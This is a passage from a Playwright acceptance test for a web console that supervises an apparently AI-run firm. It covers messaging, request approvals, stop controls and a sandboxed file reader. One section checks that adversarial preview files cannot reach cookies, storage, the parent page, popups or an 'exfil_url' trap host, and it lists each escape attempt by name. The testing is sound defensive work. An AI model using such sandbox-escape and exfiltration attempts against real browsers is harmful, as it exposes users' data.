                first = page.locator(".message-card").filter(has_text="Synthetic first message")
                expect(first).to_be_visible()
                reply_button = first.get_by_role("button", name="Reply")
                reply_button.focus()
                # Also reorder the feed while preserving the focused card and refreshing metadata.
                runtime.messaging.send(
                    analyst,
                    [OWNER],
                    [],
                    "A new message while Reply is focused",
                    request_id="browser-focus-refresh",
                )
                with page.expect_response(lambda r: "/api/messages?" in r.url):
                    page.locator("#refresh").evaluate("node => node.click()")
                expect(page.locator("#messages")).to_contain_text(
                    "A new message while Reply is focused"
                )
                expect(reply_button).to_be_focused()
                report.check("inbox_reply_focus_survives_feed_refresh", True)
                conversation_id = page.evaluate(
                    "async () => (await (await fetch('/api/messages?limit=10')).json())"
                    ".messages.find(message => message.body === 'Synthetic first message')"
                    ".conversation_id"
                )
                first.get_by_role("button", name="Reply").click()
                expect(first.locator("#send-form")).to_be_visible()
                expect(page.locator("#send-status")).not_to_contain_text(conversation_id)
                page.locator("#send-body").fill("Synthetic reply in same conversation")
                page.locator("#send-form button[type=submit]").click()
                expect(page.locator("#messages")).to_contain_text(
                    "Synthetic reply in same conversation"
                )
                messages = page.evaluate(
                    "async () => (await (await fetch('/api/messages?limit=10')).json()).messages"
                )
                conversation_messages = [
                    message
                    for message in messages
                    if message["body"]
                    in ("Synthetic first message", "Synthetic reply in same conversation")
                ]
                assert len(conversation_messages) == 2, conversation_messages
                assert all(m["conversation_id"] == conversation_id for m in conversation_messages)
                report.check("send_reply_same_conversation", True, {
                    "conversation": conversation_id,
                })

                # The server records a send, but the browser loses its response. Submitting
                # the unchanged draft again reuses its operation key, so the server replays
                # the recorded send instead of duplicating it.
                def lose_send_response(route):
                    # Playwright's API fetch omits browser-controlled Fetch Metadata.
                    recorded = route.fetch(
                        headers={
                            **route.request.all_headers(),
                            "origin": base,
                            "sec-fetch-site": "same-origin",
                        }
                    )
                    assert recorded.status == 200, recorded.text()
                    route.abort()

                page.route("**/api/messages/send", lose_send_response)
                page.locator("#send-recipients").select_option(analyst)
                page.locator("#send-body").fill("Receipt recovery probe")
                page.locator("#send-form button[type=submit]").click()
                expect(page.locator("#send-status")).to_contain_text(
                    "submit it unchanged to retry safely"
                )
                expect(page.locator("#send-body")).to_have_value("Receipt recovery probe")
                expect(page.locator("#new-message-draft")).to_be_visible()
                page.unroute("**/api/messages/send")
                with page.expect_response(lambda r: r.url.endswith("/api/messages/send")) as retry:
                    page.locator("#send-form button[type=submit]").click()
                assert retry.value.status == 200, retry.value.text()
                expect(page.locator("#send-status")).to_have_text("Sent.")
                expect(page.locator("#new-message-draft")).to_be_hidden()
                recovered = page.evaluate(
                    "async () => (await (await fetch('/api/messages?limit=100')).json()).messages"
                )
                assert sum(m["body"] == "Receipt recovery probe" for m in recovered) == 1
                report.check("composer_retry_replays_recorded_send", True)

                navigate("overview")
                expect(page.locator("#decision-list")).to_contain_text("synthetic/resource-1")
                request1 = page.locator(".request-card").filter(has_text="synthetic/resource-1")
                request1.get_by_role("button", name="Approve", exact=True).click()
                expect(page.locator("#notice")).to_contain_text("Approved synthetic/resource-1.")
                expect(page.locator("#decision-list")).not_to_contain_text("synthetic/resource-1")
                expect(page.locator("#decision-list")).to_contain_text("synthetic/resource-2")
                request2 = page.locator(".request-card").filter(has_text="synthetic/resource-2")
                request2.get_by_role("button", name="Decline…", exact=True).click()
                reason = request2.locator(".deny-form textarea")
                expect(reason).to_have_attribute("required", "")
                request2.get_by_role("button", name="Decline request", exact=True).click()
                expect(request2).to_be_visible()
                assert not reason.evaluate("node => node.checkValidity()")
                reason.fill("Synthetic review declined")
                reason.focus()
                refresh_overview()
                expect(reason).to_be_visible()
                expect(reason).to_have_value("Synthetic review declined")
                expect(reason).to_be_focused()
                report.check("denial_draft_and_focus_survive_poll", True)
                request2.get_by_role("button", name="Decline request", exact=True).click()
                expect(page.locator("#notice")).to_contain_text("Declined synthetic/resource-2.")
                expect(page.locator("#decision-list")).not_to_contain_text("synthetic/resource-2")
                report.check("grant_and_deny_visible", True)

                navigate("inbox")
                expect(page.locator("#notice")).to_be_hidden()
                page.locator('#inbox-views button[data-view="all"]').click()
                decisions = page.locator("#messages .decision-row")
                expect(decisions.filter(has_text="synthetic/resource-1")).to_contain_text("you")
                expect(decisions.filter(has_text="synthetic/resource-2")).to_contain_text("you")
                # Both disclosures start closed; land on the chosen ID, not just System.
                expect(page.locator("#history")).not_to_have_attribute("open", "")
                request_records = page.evaluate(
                    "async () => (await (await fetch('/api/requests')).json()).recent"
                )
                for resource in ("synthetic/resource-1", "synthetic/resource-2"):
                    chosen = next(r for r in request_records if r["resource"] == resource)
                    decision_link = decisions.filter(has_text=resource).get_by_role(
                        "link", name="Decision record"
                    )
                    decision_link.focus()
                    decision_link.press("Enter")
                    record = page.locator(
                        f'#decision-history [data-record-id="{chosen["request_id"]}"]'
                    )
                    expect(record).to_be_focused()
                    expect(record).to_contain_text(resource)
                    assert_in_viewport(record)
                    expect(page.locator("#history")).to_have_attribute("open", "")
                    expect(page.locator("#decision-history").locator("..")).to_have_attribute(
                        "open", ""
                    )
                    page.locator("#decision-history").locator("..").locator(
                        ":scope > summary"
                    ).click()
                    page.locator("#history > summary").click()
                    page.go_back()
                    expect(page.locator("#route-inbox")).to_be_visible()
                report.check("decision_record_navigation_reveals_requested_id", True, {
                    "records": 2,
                })
                screenshot_destination("inbox")
                report.check("inbox_decision_records", True)
                author = page.locator("#messages .message-header .role-name").filter(
                    has_text="Maya Chen"
                ).first
                expect(author.locator(".role-path")).to_have_text("founder/analyst")
                header = author.locator("xpath=..")
                assert header.bounding_box()["height"] < 40, header.bounding_box()
                expect(page.locator("#messages .message-header").filter(
                    has_text="to founder/analyst (Action)"
                ).first).to_be_visible()
                report.check("inbox_authors_titled_recipients_by_path", True)
                page.set_viewport_size({"width": 390, "height": 1000})
                layout = page.locator("#messages .message-header").evaluate_all(
                    """headers => headers.map(header => {
                        const top = (node) => node.getBoundingClientRect().top;
                        const first = [...header.querySelector(".message-who").children]
                            .find((node) => node.getClientRects().length);
                        const when = header.querySelector(".message-when");
                        return {
                            first: top(first),
                            time: top(when.querySelector("time")),
                            info: top(when.querySelector(".info-button")),
                            right: header.getBoundingClientRect().right,
                        };
                    })"""
                )
                assert layout, "no message headers"
                for line in layout:
                    # The time and its reveal share the header's first line (the author's,
                    # or the badges' when they push the author down), inside the page.
                    assert abs(line["time"] - line["first"]) <= 6, line
                    assert abs(line["info"] - line["first"]) <= 6, line
                    assert line["right"] <= 390, line
                assert page.evaluate(
                    "document.documentElement.scrollWidth <= innerWidth"
                ), "horizontal overflow at 390 px"
                page.set_viewport_size({"width": 1440, "height": 1000})
                report.check("inbox_header_time_on_first_line_at_390", True, {
                    "headers": len(layout),
                })

                navigate("team")
                analyst_path = page.locator(
                    ".role-heading .role-path", has_text=re.compile(r"^founder/analyst$")
                )
                role = page.locator(".role-card").filter(has=analyst_path)
                disclosure = role.locator(".mandate-details")
                execution = role.locator(".execution-details")
                summaries = role.locator(".role-disclosures summary")
                assert summaries.nth(0).bounding_box()["y"] == summaries.nth(1).bounding_box()["y"]
                with page.expect_response(
                    lambda r: f"/api/roles/{analyst}?section=mandate" in r.url
                ) as mandate:
                    disclosure.locator("summary").click()
                assert mandate.value.status == 200
                expect(disclosure.locator(".role-mandate")).to_contain_text(
                    "Synthetic analyst for UI acceptance."
                )
                execution.locator("summary").click()
                # Rows with values, then one None row and one Unavailable row naming the rest.
                labels = execution.locator(".role-facts dt").evaluate_all(
                    "nodes => nodes.map(node => node.firstChild.textContent)"
                )
                for fact in ("Settings", "Profile", "Level", "Readiness reasons", "Joined"):
                    assert fact in labels[:-2], labels
                assert labels[-2:] == ["None", "Unavailable"], labels
                values = execution.locator(".role-facts dd > span:first-child").all_inner_texts()
                assert not any(value.startswith("Unavailable") for value in values), values
                assert "Hold" in values[-2], values
                unreported = execution.locator(".role-facts dd").last.locator(".info-content")
                for fact in ("Model", "Effort", "Tokens", "Context"):
                    assert fact in unreported.text_content(), unreported.text_content()
                disclosure.locator("summary").focus()
                with page.expect_response(lambda r: r.url.endswith("/api/snapshot")):
                    page.locator("#refresh").evaluate("node => node.click()")
                page.wait_for_load_state("networkidle")
                expect(disclosure).to_have_attribute("open", "")
                expect(execution).to_have_attribute("open", "")
                expect(disclosure.locator("summary")).to_be_focused()
                screenshot_destination("team")
                report.check("team_mandate_and_persistent_role_disclosure", True)

                with page.expect_response(
                    lambda response: response.url.endswith("/api/control/resume")
                ) as resume_response:
                    control_action("resume")
                assert resume_response.value.status == 202, resume_response.value.status
                assert "resume" in control.calls, control.calls
                expect(page.locator("#resume-firm")).to_be_disabled()
                with page.expect_response(
                    lambda response: response.url.endswith("/api/control/stop")
                ) as stop_response:
                    control_action("stop")
                assert stop_response.value.status == 200, stop_response.value.status
                expect(page.locator("#resume-firm")).to_be_enabled()
                assert control.calls == ["resume", "stop"], control.calls
                report.check("stopped_resume_control", True, {
                    "resume_and_stop_buttons_exercised": True,
                    "control_calls": control.calls.copy(),
                })
                with page.expect_response(lambda r: r.url.endswith("/api/control/resume")):
                    control_action("resume")
                activation = runtime.admit()
                assert activation is not None
                runtime.mark_started(activation.activation_id)
                with page.expect_response(lambda r: r.url.endswith("/api/control/stop")):
                    control_action("stop")
                expect(page.locator("#lifecycle-state")).to_contain_text(
                    "Firm: stopping after current work"
                )
                assert runtime.status()["state"] == "draining"
                expect(page.locator("#stop-firm")).to_be_disabled()
                expect(page.locator("#force-stop-firm")).to_be_enabled()
                with page.expect_response(
                    lambda r: r.url.endswith("/api/control/force-stop")
                ) as force:
                    control_action("force-stop")
                assert force.value.status == 200
                assert runtime.status()["state"] == "stopping"
                expect(page.locator("#force-stop-firm")).to_be_disabled()
                runtime.finish(activation.activation_id, outcome="interrupted")
                page.locator("#refresh").evaluate("node => node.click()")
                expect(page.locator("#resume-firm")).to_be_enabled()
                assert control.calls == ["resume", "stop", "resume", "stop", "force-stop"]
                report.check("force_stop_dialog_confirmation", True)
                report.check("force_stop_while_draining", True)

                navigate("system")
                if not page.locator("#analysis").evaluate("node => node.open"):
                    page.locator("#analysis summary").click()
                page.locator('#analysis-tabs button[data-section="readiness"]').click()
                navigate("overview")
                navigate("system")
                expect(
                    page.locator('#analysis-tabs button[data-section="readiness"]')
                ).to_have_attribute("aria-pressed", "true")
                report.check("persistent_analysis_panel", True)
                expect(page.locator('#analysis-tabs button[data-section="mac"]')).to_be_hidden()
                page.locator("#analysis > summary").click()
                page.locator("#history > summary").click()
                for title in (
                    "Decisions", "Incidents", "Stops and drains", "Failed work periods",
                    "GitHub", "Model sessions",
                ):
                    section = page.locator("#history .history-section").filter(
                        has=page.locator("summary", has_text=re.compile(f"^{title}$"))
                    )
                    section.locator(":scope > summary").click()
                    assert section.inner_text().strip() != title, f"Empty history section: {title}"
                expect(page.locator("#decision-history")).to_contain_text("synthetic/resource-1")
                expect(page.locator("#decision-history")).to_contain_text("by you")
                expect(page.locator("#incident-history")).to_contain_text("cleared by you")
                screenshot_destination("system")
                report.check("system_history_sections_and_attribution", True)

                navigate("inbox")
                page.locator('#inbox-views button[data-view="all"]').click()
                delivery = page.locator("#messages .message-card").filter(
                    has_text="The shortlist is ready to read."
                )
                chip = delivery.locator(".attachment-chip")
                expect(chip.get_by_role("link", name="Download")).to_be_visible()
                chip.get_by_role("link", name="Read", exact=True).click()
                expect(page.locator("#result-reader")).to_be_visible()
                markdown = page.frame_locator("#reader-frame")
                expect(markdown.get_by_role(
                    "heading", name="Opportunity shortlist report"
                )).to_be_visible()
                expect(markdown.get_by_role("table")).to_be_visible()
                expect(markdown.get_by_role("cell", name="Customs brokerage")).to_be_visible()
                expect(markdown.locator("script, #raw-html")).to_have_count(0)
                expect(markdown.locator("body")).not_to_have_attribute("data-markdown-script-ran")
                expect(page.locator("#reader-frame")).to_have_attribute("sandbox", "")
                expect(page.locator("#reader-about")).to_contain_text(
                    "Opportunity shortlist report delivered"
                )
                read_link = page.locator("#result-list").get_by_role("link", name="Read")
                read_link.focus()
                read_handle = read_link.element_handle()
                frame_handle = page.locator("#reader-frame").element_handle()
                runtime.messaging.send(
                    analyst, [OWNER], [], "Sharing this report again for reference.",
                    subject="Report shared again", attachments=[
                        f"{Layout.for_role(sandbox_role_id(analyst)).drive}/"
                        "org/founder/analyst/work/opportunity-shortlist.md"
                    ], request_id="browser-report-again")
                expect(page.locator("#reader-about")).to_contain_text("Report shared again")
                expect(page.locator("#result-list .result-card").first).to_contain_text(
                    "Report shared again"
                )
                assert read_handle.evaluate("node => node === document.activeElement")
                assert frame_handle.evaluate("node => node.isConnected")
                about = page.locator("#reader-about")
                expect(about.locator(".info")).to_have_count(1)
                expect(about.locator(".info button")).to_have_attribute(
                    "aria-label", "File details"
                )
                expect(about.locator(".info-content")).to_be_hidden()
                details_text = about.locator(".info-content").text_content()
                assert "Path: org/founder/analyst/work/opportunity-shortlist.md" in details_text
                deliveries = page.request.get(base + "/api/results").json()["results"]
                assert len(deliveries) == 2
                for delivery in deliveries:
                    assert delivery["message_id"] in details_text
                    assert delivery["conversation_id"] in details_text
                expect(about.get_by_role("link", name="Report shared again")).to_be_visible()
                for height in (750, 1000):
                    page.set_viewport_size({"width": 1440, "height": height})
                    frame_height = page.locator("#reader-frame").evaluate(
                        "frame => frame.getBoundingClientRect().height"
                    )
                    assert abs(frame_height - height * 0.8) <= 2
                report.check("reader_single_disclosure_and_viewport_height", True)
                report.check("result_refresh_preserves_focus_and_preview", True)
                page.get_by_role("button", name="Write a follow-up").click()
                expect(page.locator("#results-composer #send-body")).to_be_focused()
                expect(page.locator("#send-attachment")).to_have_text(
                    "Attached: opportunity-shortlist.md"
                )
                page.locator("#send-body").fill("Expand the customs brokerage evidence.")
                screenshot_destination("results-reader")
                with page.expect_response(
                    lambda response: response.url.endswith("/api/messages/reply")
                ) as followup:
                    page.locator("#send-form button[type=submit]").click()
                assert followup.value.status == 200, followup.value.text()
                sent_id = followup.value.json()["message_id"]
                sent = runtime.messaging.read(analyst, sent_id)["messages"][0]
                assert sent["body"] == "Expand the customs brokerage evidence."
                assert sent["attachments"] == [{
                    "path": "org/founder/analyst/work", "name": "opportunity-shortlist.md",
                }]
                source = runtime.messaging.read(analyst, sent["reply_to"])["messages"][0]
                assert sent["conversation_id"] == source["conversation_id"]
                assert source["subject"] == "Opportunity shortlist report delivered"
                report.check("markdown_reader_and_attached_followup", True)
                page.locator("#reader-about").get_by_role(
                    "link", name="Opportunity shortlist report delivered"
                ).click()
                delivered_card = page.locator(
                    f'#messages [data-message-id="{source["message_id"]}"]'
                )
                expect(delivered_card).to_be_focused()
                expect(delivered_card.locator(".badge")).to_have_text("Done")
                page.go_back()
                expect(page.locator("#result-reader")).to_be_visible()
                expect(page.frame_locator("#reader-frame").get_by_role(
                    "heading", name="Opportunity shortlist report"
                )).to_be_visible()
                report.check("result_delivery_link_and_reader_back_navigation", True)

                navigate("overview")
                navigate("results")
                page.locator("#file-root").select_option("org/founder/analyst/work")
                page.locator("#refresh-files").click()
                expect(page.locator("#file-list")).to_contain_text("inline.html")
                screenshot_destination("results")
                with page.expect_download() as download_info:
                    page.locator(".file-entry").filter(has_text="download.txt").get_by_role(
                        "link", name="Download"
                    ).click()
                download = download_info.value
                downloaded_path = Path(temp) / "downloaded.txt"
                download.save_as(downloaded_path)
                assert downloaded_path.read_bytes() == b"synthetic attachment payload\n"
                report.check("file_navigation_download", True, {
                    "download_name": download.suggested_filename,
                })

                # Folder files open in the same isolated reader as delivered files.
                def read_folder_file(name):
                    page.locator(".file-entry").filter(has_text=name).get_by_role(
                        "link", name="Read", exact=True
                    ).click()
                    expect(page.locator("#result-reader")).to_be_visible()
                    expect(page.locator("#reader-title")).to_have_text(name)
                    expect(page.locator("#reader-frame")).to_have_attribute(
                        "sandbox", "allow-scripts"
                    )
                    return page.url, page.frame_locator("#reader-frame")

                _, frame = read_folder_file("inline.html")
                expect(frame.locator("#result")).to_have_text("inline script executed")
                expect(frame.locator("body")).to_have_attribute("data-parent-blocked", "true")
                expect(frame.locator("body")).to_have_attribute("data-storage-blocked", "true")
                expect(frame.locator("body")).to_have_attribute("data-cookie-blocked", "true")
                expect(page.locator("#reader-follow-up button")).to_have_count(0)
                expect(page.locator("dialog")).to_have_count(1)
                report.check("isolated_inline_preview", True)
                page.go_back()
                expect(page.locator("#result-reader")).to_be_hidden()
                expect(page.locator("#reader-frame")).not_to_have_attribute("src", re.compile("."))
                report.check("back_from_folder_file_closes_reader_and_clears_frame", True)

                reader_url, frame = read_folder_file("adversarial.html")
                expect(frame.locator("#attack")).to_have_text("adversarial preview")
                page.wait_for_timeout(300)
                assert page.url == reader_url, page.url
                assert not observed["popups"], observed["popups"]
                expect(frame.locator("body")).not_to_have_attribute("data-external-script-ran")
                assert not _TrapHandler.hits, _TrapHandler.hits
                assert observed["external_requests"] == [f"{exfil_url}/external-script"], observed[
                    "external_requests"
                ]
                assert any("script-src 'unsafe-inline'" in line for line in observed["console"]), (
                    observed["console"]
                )
                assert any("connect-src 'none'" in line for line in observed["console"]), observed[
                    "console"
                ]
                assert any("allow-forms" in line for line in observed["console"]), observed[
                    "console"
                ]
                assert any("allow-popups" in line for line in observed["console"]), observed[
                    "console"
                ]
                frame.locator("#external-anchor").click()
                page.wait_for_timeout(300)
                assert page.url == reader_url, page.url
                assert not observed["popups"], observed["popups"]
                assert not _TrapHandler.hits, _TrapHandler.hits
                frame.locator("#self-anchor").click()
                page.wait_for_timeout(300)
                assert page.url == reader_url, page.url
                assert not observed["popups"], observed["popups"]
                assert not _TrapHandler.hits, _TrapHandler.hits
                assert observed["frame_navigations"][-1] == "chrome-error://chromewebdata/", (
                    observed["frame_navigations"]
                )
                assert any("frame-src" in line for line in observed["console"]), observed["console"]

                reader_url, frame = read_folder_file("meta-refresh.html")
                expect(frame.locator("#meta")).to_have_text("meta refresh test")
                page.wait_for_timeout(1300)
                assert page.url == reader_url, page.url
                assert observed["frame_navigations"][-1] == "chrome-error://chromewebdata/", (
                    observed["frame_navigations"]
                )
                assert any(
                    "meta-refresh-target" in line and "frame-src" in line
                    for line in observed["console"]
                ), observed["console"]
                report.check("adversarial_preview_boundaries", True, {
                    "attempts": [
                        "parent DOM",
                        "cookie",
                        "localStorage",
                        "fetch",
                        "external script",
                        "form",
                        "popup",
                        "top navigation",
                        "meta refresh",
                        "iframe self-navigation",
                        "external anchor",
                    ],
                    "browser_external_request_events": observed["external_requests"],
                    "external_http_trap_hits": _TrapHandler.hits.copy(),
                    "popups": observed["popups"],
                    "preview_frame_navigations": observed["frame_navigations"],
                    "navigation_guard": "parent frame-src allowlist and opaque iframe sandbox",
                    "csp_diagnostics": sorted(
                        {
                            line
                            for line in observed["console"]
                            if "Content-Security-Policy" in line
                            or "Content Security Policy" in line
                            or "navigate-to" in line
                        }
                    ),
                })
                if args.screenshot:
                    navigate("overview")
                    page.evaluate("window.scrollTo(0, 0)")
                    args.screenshot.parent.mkdir(parents=True, exist_ok=True)
                    page.screenshot(path=str(args.screenshot), full_page=True)
                with page.expect_response(lambda r: r.url.endswith("/api/control/close")) as closed:
                    control_action("close")
                assert closed.value.status == 202
                assert control.calls[-1] == "close"
                report.check("close_dialog_confirmation", True)

                # A notice's current status must survive falling out of recent decisions.
                with runtime.store.transaction() as db:
                    request = runtime.requests.ask_owner(
                        db, {"employee_id": analyst, "activation_id": None},
                        "browser_acceptance", "synthetic/old-access", "Status probe", "review",
                    )
                    request_row = runtime.requests.pending(db, request["request_id"])
                    runtime.messaging.notice(
                        db, [OWNER], "Immutable access notice.", subject="Old access status probe",
                        regarding={"kind": "request", "id": request["request_id"]},
                    )
                navigate("inbox")
                page.locator('#inbox-views button[data-view="all"]').click()
                request_notice = page.locator("#messages .message-card").filter(
                    has_text="Old access status probe"
                )
                expect(request_notice.locator(".request-status")).to_have_text(
                    "Request now: Pending"
                )
                for status in ("granted", "denied", "withdrawn"):
                    with runtime.store.transaction() as db:
                        runtime.requests.answer(db, [request_row], status, decided_by="owner")
                        if status == "withdrawn":
                            for index in range(50):
                                newer = runtime.requests.ask_owner(
                                    db, {"employee_id": analyst, "activation_id": None},
                                    "browser_acceptance", f"synthetic/newer-{index}",
                                    "Newer decision", "review",
                                )
                                runtime.requests.answer(
                                    db, [runtime.requests.pending(db, newer["request_id"])],
                                    "withdrawn", decided_by="runtime",
                                )
                    page.locator("#refresh").evaluate("node => node.click()")
                    expect(request_notice.locator(".request-status")).to_have_text(
                        "Request now: " + {
                            "granted": "Approved", "denied": "Declined", "withdrawn": "Withdrawn",
                        }[status]
                    )
                    expect(request_notice.locator(".message-body")).to_have_text(
                        "Old access status probe\n\nImmutable access notice."
                    )
                recent = page.request.get(base + "/api/requests").json()["recent"]
                assert len(recent) == 50
                assert request["request_id"] not in {item["request_id"] for item in recent}
                report.check("request_notice_status_outside_recent_decisions", True, {
                    "newer_decisions": 50,
                    "statuses": ["pending", "granted", "denied", "withdrawn"],
                })

                # A separate page supplies a bounded mail fixture so paging probes do not
                # bury the main fixture's history, conversations, or screenshots.
                envelope = page.evaluate(
                    "async () => (await (await fetch('/api/inbox?view=all&limit=1')).json())"
                    ".messages[0]"
                )
                window_messages = []
                for index in range(205):
                    message = json.loads(json.dumps(envelope))
                    message.update(
                        message_id=f"window-{index:03d}",
                        sequence=1000 - index,
                        conversation_id="window-conversation",
                        subject=f"Window message {index}",
                        body="A long message. " * 80 if index == 0 else f"Body {index}",
                        created_at=time.time() - index,
                        author={"employee_id": analyst, "address": "founder/analyst"},
                        owner_delivery={"disposition": "pending", "disposition_at": None},
                        regarding=None,
                    )
                    window_messages.append(message)
                window_messages[170].update(
                    author={"employee_id": "runtime", "address": "runtime"},
                    regarding={
                        "kind": "incident", "id": "window-incident", "status": "open",
                        "resolved_at": None, "resolved_by": None,
                    },
                )
                window_calls = []

                def serve_window(route):
                    params = parse_qs(urlsplit(route.request.url).query)
                    limit = int(params.get("limit", ["50"])[0])
                    before = int(params.get("before", ["0"])[0])
                    window_calls.append((limit, before))
                    view = params.get("view", ["new"])[0]
                    eligible = [
                        message for message in window_messages
                        if view == "all" or message["owner_delivery"]["disposition"]
                        == ("pending" if view == "new" else "dismissed")
                    ]
                    end = before + limit
                    route.fulfill(json={
                        "messages": eligible[before:end],
                        "next_cursor": str(end) if end < len(eligible) else None,
                    })

                window_page = browser.new_page(viewport={"width": 1440, "height": 1000})
                window_page.route("**/api/inbox?**", serve_window)
                window_page.goto(
                    f"{base}/unlock/{app.state.console_key}", wait_until="networkidle"
                )
                expect(window_page.locator("#owner-mail a.mail-line")).to_have_count(10)
                overview_line = window_page.locator(
                    '#owner-mail a[href="#inbox?message=window-005"]'
                )
                overview_line.focus()
                overview_line.press("Enter")
                window_page.wait_for_load_state("networkidle")
                opened = window_page.locator('#messages [data-message-id="window-005"]')
                expect(opened).to_be_focused()
                assert_in_viewport(opened)
                report.check("keyboard_overview_mail_line_reveals_inbox_message", True)
                # Keyboard activation does not let Playwright scroll the editor for us.
                inbox_reply = window_page.locator(
                    '#messages [data-message-id="window-020"]'
                ).get_by_role("button", name="Reply", exact=True)
                inbox_reply.focus()
                inbox_reply.press("Enter")
                window_page.wait_for_load_state("networkidle")
                editor = window_page.locator("#send-body")
                expect(editor).to_be_focused()
                assert_in_viewport(editor)
                assert window_page.evaluate("scrollY") > 1000
                report.check("keyboard_inbox_reply_long_feed_focus_and_viewport", True)
                window_page.locator("#cancel-reply").click()
                window_page.locator('#inbox-views button[data-view="new"]').click()
                target = window_page.locator('#messages [data-message-id="window-020"]')
                target.get_by_role("button", name="Reply", exact=True).press("Enter")
                expect(editor).to_be_focused()
                editor.fill("Draft survives the target leaving New")
                editor.evaluate("node => node.setSelectionRange(6, 14, 'backward')")
                editor_top = editor.bounding_box()["y"]
                window_messages[20]["owner_delivery"].update(
                    disposition="dismissed", disposition_at=time.time()
                )
                # Let the normal poll remove the target, without touching focus or scroll.
                expect(target).to_have_count(0, timeout=10000)
                expect(editor).to_be_focused()
                expect(editor).to_have_value("Draft survives the target leaving New")
                assert editor.evaluate(
                    "node => [node.selectionStart, node.selectionEnd, node.selectionDirection]"
                ) == [6, 14, "backward"]
                assert_in_viewport(editor)
                # At the end of the page the browser can clamp scrollY; otherwise the
                # editor keeps its exact viewport position after being reparented.
                assert abs(editor.bounding_box()["y"] - editor_top) < 2 or window_page.evaluate(
                    "Math.abs(scrollY + innerHeight - document.documentElement.scrollHeight) < 2"
                ), {"before": editor_top, "after": editor.bounding_box()["y"]}
                report.check("reply_target_leaves_new_preserves_editor_and_viewport", True)
                window_page.locator("#cancel-reply").click()
                window_page.locator('#inbox-views button[data-view="all"]').click()
                window_cards = window_page.locator("#messages .message-card")
                expect(window_cards).to_have_count(50)
                long_card = window_page.locator('#messages [data-message-id="window-000"]')
                long_body = long_card.locator(".message-body")
                assert len(long_body.inner_text()) < len(window_messages[0]["body"])
                long_toggle = long_card.get_by_role("button", name="Show full message")
                long_toggle.click()
                expect(long_body).to_have_text(window_messages[0]["body"])
                for count in (100, 150, 200):
                    window_page.locator("#inbox-more").click()
                    expect(window_cards).to_have_count(count)
                expect(window_page.locator("#inbox-more")).to_be_hidden()
                long_toggle = long_card.get_by_role("button", name="Show less", exact=True)
                long_toggle.focus()
                older_card = window_page.locator('#messages [data-message-id="window-175"]')
                expect(older_card.locator(".badge")).to_have_text("New")
                window_messages[175]["owner_delivery"].update(
                    disposition="dismissed", disposition_at=time.time()
                )
                window_messages[170]["regarding"].update(
                    status="resolved", resolved_at=time.time(), resolved_by="owner"
                )
                calls_before_refresh = len(window_calls)
                window_page.locator("#refresh").evaluate("node => node.click()")
                expect(older_card.locator(".badge")).to_have_text("Done")
                expect(window_page.locator(".incident-status:visible")).to_contain_text(
                    "cleared by you"
                )
                assert window_calls[calls_before_refresh:calls_before_refresh + 2] == [
                    (100, 0), (100, 100)
                ], window_calls
                expect(window_cards).to_have_count(200)
                expect(long_body).to_have_text(window_messages[0]["body"])
                expect(long_toggle).to_be_focused()
                expect(long_toggle).to_have_attribute("aria-expanded", "true")
                stamp = long_card.locator("time")
                expect(stamp).to_have_text(re.compile(r"^\d{2}:\d{2}$"))
                stamp_handle = stamp.element_handle()
                window_page.clock.set_fixed_time((time.time() + 86400) * 1000)
                expected_date = stamp.evaluate(
                    "node => new Date(Number(node.dataset.timestamp) * 1000).toLocaleDateString()"
                )
                expect(stamp).to_contain_text(expected_date)
                assert stamp_handle.evaluate("node => node.isConnected")
                report.check("retained_message_timestamp_refreshes_across_midnight", True)
                window_page.close()
                report.check("inbox_loaded_window_replaced_and_long_body_persists", True, {
                    "loaded_messages": 200,
                    "refreshed_pages": [[100, 0], [100, 100]],
                })

                # Exercise the real API with excluded messages ahead of eligible role mail.
                founder = page.evaluate(
                    "async () => (await (await fetch('/api/snapshot')).json())"
                    ".roles.find(role => role.address === 'founder').employee_id"
                )
                for index in range(60):
                    runtime.messaging.send(
                        analyst,
                        [founder],
                        [],
                        f"Mixed-source role mail {index}",
                        subject=f"Mixed-source role mail {index}",
                        request_id=f"mixed-role-{index}",
                    )
                dismissed_ids = [
                    runtime.messaging.send(
                        analyst,
                        [OWNER],
                        [],
                        f"Excluded owner mail {index}",
                        subject=f"Excluded owner mail {index}",
                        request_id=f"mixed-owner-{index}",
                    )["message_id"]
                    for index in range(210)
                ]
                for offset in range(0, len(dismissed_ids), 100):
                    runtime.messaging.dismiss_exact(
                        OWNER, dismissed_ids[offset:offset + 100],
                        request_id=f"mixed-dismiss-{offset}",
                    )
                runtime.messaging.send(
                    analyst,
                    [OWNER],
                    [],
                    "Mixed-source pending owner mail",
                    subject="Mixed-source pending owner mail",
                    request_id="mixed-pending",
                )
                mixed = browser.new_page(viewport={"width": 1440, "height": 1000})
                mixed.goto(f"{base}/unlock/{app.state.console_key}", wait_until="networkidle")
                mixed.locator('#destinations a[href="#inbox"]').click()
                mixed.locator("#include-role-mail").check()
                expect(mixed.locator("#messages .message-card")).to_have_count(50)
                expect(mixed.locator("#messages")).to_contain_text("Mixed-source role mail 59")
                expect(mixed.locator("#messages")).to_contain_text(
                    "Mixed-source pending owner mail"
                )
                expect(mixed.locator("#messages")).not_to_contain_text("Excluded owner mail")
                mixed.locator("#inbox-more").click()
                expect(mixed.locator("#messages .message-card").filter(
                    has_text="Mixed-source role mail"
                )).to_have_count(60)
                expect(mixed.locator("#messages")).to_contain_text("Mixed-source role mail 0")
                expect(mixed.locator("#messages")).not_to_contain_text("Excluded owner mail")
                mixed.close()
                report.check("mixed_source_paging_excludes_210_dismissed_owner_messages", True, {
                    "eligible_role_messages": 60,
                })

                configured_snapshot = page.evaluate(
                    "async () => (await fetch('/api/snapshot')).json()"
                )
                configured_snapshot["mac"] = {"configured": True, "stations": []}
                configured_snapshot["accounts"]["accounts"] = [{
                    "account_id": "synthetic-account", "provider": "codex",
                    "active": 0, "max_active": 2, "isolated": 0,
                    "subscription_quota": {
                        "state": "fresh", "observed_at": time.time(),
                        "checked_at": time.time(), "polled": True,
                        "windows": [{
                            "label": "Weekly", "used_percent": 20,
                            "resets_at": time.time() + 86400, "expired": False,
                        }],
                    },
                }]
                configured_network = page.evaluate(
                    "async () => (await fetch('/api/analysis/network?limit=200')).json()"
                )
                configured_network["allowed_hosts"] = [
                    {"host": "example.org", "source": "configured"}
                ]
                configured_page = browser.new_page()
                configured_page.route(
                    "**/api/snapshot", lambda route: route.fulfill(json=configured_snapshot)
                )
                configured_page.route(
                    "**/api/analysis/network?**",
                    lambda route: route.fulfill(json=configured_network),
                )
                configured_page.goto(
                    f"{base}/unlock/{app.state.console_key}", wait_until="networkidle"
                )
                configured_page.locator('#destinations a[href="#system"]').click()
                configured_page.locator("#analysis > summary").click()
